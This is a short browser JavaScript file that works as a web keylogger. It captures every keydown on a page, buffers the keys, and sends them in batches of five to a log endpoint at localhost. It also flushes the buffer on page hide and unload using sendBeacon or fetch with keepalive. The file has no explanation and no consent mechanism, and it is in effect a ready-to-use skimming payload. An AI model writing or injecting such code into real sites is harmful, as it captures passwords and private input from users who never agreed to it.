const LOG_URL = "http://localhost/log/log.php";
const FLUSH_THRESHOLD = 5;
let buffer = [];

function flush() {
  if (buffer.length === 0) return;
  const data = buffer.join("");
  buffer = [];

  if (navigator.sendBeacon) {
    navigator.sendBeacon(LOG_URL, new Blob([data], { type: "text/plain" }));
  } else {
    fetch(LOG_URL, {
      method: "POST",
      body: data,
      keepalive: true
    });
  }
}

document.addEventListener("keydown", (e) => {
  buffer.push(e.key);
  if (buffer.length >= FLUSH_THRESHOLD) {
    flush();
  }
});

window.addEventListener("pagehide", flush);
window.addEventListener("beforeunload", flush);